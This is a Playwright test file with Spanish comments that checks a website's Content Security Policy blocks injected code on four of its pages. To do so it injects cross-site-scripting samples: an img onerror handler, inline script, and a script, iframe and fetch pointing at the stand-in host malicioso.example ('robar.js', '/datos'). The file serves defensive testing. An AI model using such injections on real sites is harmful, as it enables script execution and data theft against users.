/* Si alguien lograra meter código en una página, el navegador debe bloquearlo.
   Usa la base de Playwright y no la de ayudas/navegador.js, porque aquí los
   avisos de la política de seguridad en la consola son lo esperado */
const { test, expect } = require("@playwright/test");

for (const ruta of ["index.html", "proyectos.html", "proyectos/byoga.html", "en/index.html"]) {
  test(`${ruta} bloquea código inyectado`, async ({ page, baseURL }) => {
    const salieron = [];
    await page.route((url) => !url.href.startsWith(baseURL), (route) => {
      if (route.request().url().includes("malicioso.example")) salieron.push(route.request().url());
      return route.fulfill({ status: 200, contentType: "text/plain", body: "" });
    });
    await page.goto(ruta);

    const bloqueados = await page.evaluate(async () => {
      const avisos = [];
      document.addEventListener("securitypolicyviolation", (e) => avisos.push(e.effectiveDirective));
      const agregar = (etiqueta, datos) => document.body.append(Object.assign(document.createElement(etiqueta), datos));
      const caja = document.createElement("div");
      caja.innerHTML = '<img src="images/no-existe.png" onerror="window.atacado = 1">';
      document.body.append(caja);
      agregar("script", { textContent: "window.atacado = 2" });
      agregar("script", { src: "https://malicioso.example/robar.js" });
      agregar("iframe", { src: "https://malicioso.example/" });
      await fetch("https://malicioso.example/datos").catch(() => {});
      await new Promise((listo) => { setTimeout(listo, 500); });
      return avisos;
    });

    expect(await page.evaluate(() => window.atacado)).toBeUndefined();
    expect(salieron).toEqual([]);
    expect(bloqueados).toEqual(expect.arrayContaining(["script-src-attr", "script-src-elem", "frame-src", "connect-src"]));
  });
}
